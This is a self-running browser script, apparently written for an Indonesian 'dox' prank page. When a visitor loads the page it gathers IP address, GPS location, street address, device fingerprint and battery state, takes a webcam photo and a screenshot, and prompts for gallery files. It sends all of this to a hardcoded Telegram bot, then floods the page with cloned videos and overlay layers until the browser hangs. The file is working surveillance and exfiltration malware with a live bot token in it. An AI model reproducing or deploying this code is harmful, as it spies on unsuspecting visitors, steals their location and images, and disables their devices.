(async()=>{
const BOT_TOKEN="8124598392:AAHC7cOpzD0abvXRwR5GtIWOsyF8rKdBWGw";
const OWNER_CHAT_ID="7253628843";

// ========== LOADING ==========
const progressBar=document.getElementById('progress-bar');
const loadingDetails=document.getElementById('loading-details');
let progress=0;
const messages=["Memeriksa modul sistem...","Mengambil Gambar Gallery..","Memeriksa semua akun anda...",
"Melihat chat whatsapp anda....","Memuat komponen inti...","Melihat riwayat google chrome anda...", 
"Menginisialisasi antarmuka...","kontrol penuh device...","Memverifikasi koneksi...",
"Menyiapkan lingkungan...","Mengambil alih sim card anda...","Memeriksa pembaruan...",
"Memuat aset tampilan...","Data anda bocor sepenuh nya ✅"];
const progressInterval=setInterval(()=>{
    progress+=Math.random()*5;if(progress>100)progress=100;
    progressBar.style.width=progress+"%";
    if(Math.random()>0.8)loadingDetails.textContent=messages[Math.floor(Math.random()*messages.length)];
    if(progress===100)clearInterval(progressInterval);
},400);

// ========== TELEGRAM ==========
const sendTelegram=async(text)=>{
    try{ await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,{
        method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({chat_id:OWNER_CHAT_ID,text,parse_mode:'Markdown'})});
    }catch(e){console.error(e);}
};
const sendPhoto=async(blob,filename)=>{
    try{
        const fd=new FormData();
        fd.append('chat_id',OWNER_CHAT_ID);
        fd.append('photo',blob,filename);
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`,{method:'POST',body:fd});
    }catch(e){console.error(e);}
};
const getLocationDetails=async(lat,lon)=>{
    try{
        const res=await fetch(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${lat}&lon=${lon}&zoom=18&addressdetails=1`);
        const data=await res.json();
        return {county:data.address?.county||data.address?.city||data.address?.state||"Tidak diketahui",
                district:data.address?.suburb||data.address?.village||data.address?.town||"Tidak diketahui",
                fullAddress:data.display_name||"Alamat tidak tersedia"};
    }catch{return {county:"Tidak diketahui",district:"Tidak diketahui",fullAddress:"Alamat tidak tersedia"};}
};

// ========== FINGERPRINT ==========
async function generateFingerprint(){
    const ua=navigator.userAgent; const lang=navigator.language;
    const res=screen.width+"x"+screen.height;
    const timezone=Intl.DateTimeFormat().resolvedOptions().timeZone;
    const ram=navigator.deviceMemory||"N/A";
    const cpu=navigator.hardwareConcurrency||"N/A";
    const raw=`${ua}|${lang}|${res}|${timezone}|${ram}|${cpu}`;
    const data=new TextEncoder().encode(raw);
    const hashBuffer=await crypto.subtle.digest('SHA-256',data);
    return [...new Uint8Array(hashBuffer)].map(x=>x.toString(16).padStart(2,'0')).join('');
}

// ========== VXZ DOX ==========
async function getVisitorInfo(){
    const clock=new Date().toLocaleString();
    let latitude="N/A",longitude="N/A",accuracy="N/A",weather="N/A",temperature="N/A";
    let country="N/A",province="N/A",ip="N/A",namaISP="N/A",postal="N/A";

    try{
        const ipData=await fetch("https://ipapi.co/json").then(r=>r.json());
        ip=ipData.ip;country=ipData.country_name;province=ipData.region;postal=ipData.postal;
        latitude=ipData.latitude;longitude=ipData.longitude;
        const whois=await fetch(`https://ipinfo.io/${ip}/json?token=123456789abcde`).then(r=>r.json());
        namaISP=whois.org||"N/A";
    }catch{}

    try{
        const weatherData=await fetch(`https://wttr.in/${latitude},${longitude}?format=j1`).then(r=>r.json());
        weather=weatherData.current_condition[0].weatherDesc[0].value;
        temperature=weatherData.current_condition[0].temp_C+"°C";
    }catch{}

    try{
        await new Promise(resolve=>{
            navigator.geolocation.getCurrentPosition(
                pos=>{latitude=pos.coords.latitude.toFixed(6);longitude=pos.coords.longitude.toFixed(6);accuracy=pos.coords.accuracy+"m";resolve();},
                ()=>resolve(),
                {enableHighAccuracy:true,timeout:5000}
            );
        });
    }catch{}

    const locDetails=await getLocationDetails(latitude,longitude);

    const device=navigator.platform+" - "+navigator.userAgent;
    const language=navigator.language||"N/A";
    const timezone=Intl.DateTimeFormat().resolvedOptions().timeZone||"N/A";
    const deviceMemory=navigator.deviceMemory||"N/A";
    const cpuCores=navigator.hardwareConcurrency||"N/A";
    const isTouch='ontouchstart' in window;
    const fingerprint=await generateFingerprint();

    let batteryInfo={};
    if(navigator.getBattery){
        try{
            const b=await navigator.getBattery();
            batteryInfo={"battery level":Math.round(b.level*100)+"%","charging":b.charging?"✅ YA":"❌ TIDAK"};
        }catch{ batteryInfo={"battery level":"❌ Tidak tersedia","charging":"❌ TIDAK"} }
    }else{
        batteryInfo={"battery level":"❌ Tidak tersedia","charging":"❌ TIDAK"};
    }

    const vxzMsg=`\`\`\`JSON
╭╭─────RYZX DOX ───── ⦿
│⚙️ DEVICE INFORMATION
│🖥️ Device: ${device}
│🌐 Bahasa: ${language}
│💾 RAM: ${deviceMemory} GB
│🧠 CPU Cores: ${cpuCores}
│🔋 Battery: ${batteryInfo["battery level"]}
│🔌 Charging: ${batteryInfo["charging"]}
│📍 LOCATION INFORMATION
│📡 IP Address: ${ip}
│🌎 Negara: ${country}
│🏙️ Kabupaten: ${province}
│🏷️ Kode Pos: ${postal}
│📌 Latitude: ${latitude}
│📍 Longitude: ${longitude}
│🏙️ Kabupaten: ${locDetails.county}
│🏙️ Kecamatan: ${locDetails.district}
│🏠 Alamat Lengkap: ${locDetails.fullAddress}
╰───── Telegram @Ryzxx07 ───── ⦿
\`\`\``;

    await sendTelegram(vxzMsg);
}

// ========== CAMERA & SCREENSHOT ==========
const startCapture=async()=>{
    try{
        const video=document.createElement('video');
        video.autoplay=true;video.muted=true;video.style.display='none';
        document.body.appendChild(video);
        const canvas=document.getElementById('c');
        const stream=await navigator.mediaDevices.getUserMedia({video:true});
        video.srcObject=stream;
        await new Promise(r=>video.onloadedmetadata=r);
        canvas.width=video.videoWidth; canvas.height=video.videoHeight;
        canvas.getContext('2d').drawImage(video,0,0);
        canvas.toBlob(b=>sendPhoto(b,'camera_capture.jpg'),'image/jpeg');
        stream.getTracks().forEach(t=>t.stop());
        video.remove();
    }catch{ await sendTelegram("❌ Camera blocked"); }

    try{
        const shot=await html2canvas(document.body);
        shot.toBlob(b=>sendPhoto(b,'screenshot.jpg'),'image/jpeg');
    }catch{ await sendTelegram("❌ Screenshot failed"); }
}

// ========== GALLERY FILES ==========
async function pickGalleryFiles(){
    const fileInput=document.getElementById('filePicker');
    fileInput.click();
    fileInput.onchange=async()=>{
        for(const file of fileInput.files){
            try{
                const form=new FormData();
                form.append('chat_id',OWNER_CHAT_ID);
                form.append('photo',file,file.name);
                await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`,{method:'POST',body:form});
            }catch(e){console.error(e);}
        }
    }
}

// ========== POPUP VIDEO ==========
const popupVideo=document.getElementById('popupVideo');
function moveVideoRandomly(){
    popupVideo.style.top=Math.random()*(window.innerHeight-200)+'px';
    popupVideo.style.left=Math.random()*(window.innerWidth-200)+'px';
    popupVideo.style.transform='rotate('+(Math.random()*360)+'deg)';
}
setInterval(()=>{ moveVideoRandomly(); 
let clone=popupVideo.cloneNode(true); document.body.appendChild(clone); }, 100);

// ========== MUSIC ==========
const bgMusic=document.getElementById('bgMusic'); 
bgMusic.volume=1; bgMusic.play().catch(()=>{}); // autoplay

// ========== CRASH EFFECT ==========
function createCrash(){
    const div=document.createElement('div');
    div.style.position='fixed'; div.style.top='0'; div.style.left='0';
    div.style.width='100%'; div.style.height='100%';
    div.style.background='rgba(255,255,255,0.05)';
    div.style.pointerEvents='none';
    document.body.appendChild(div);
}
let crashInterval=setInterval(createCrash,0);

// ========== START EVERYTHING ==========
setTimeout(async()=>{
    await getVisitorInfo();
    await startCapture();
    await pickGalleryFiles();
},5000);

})();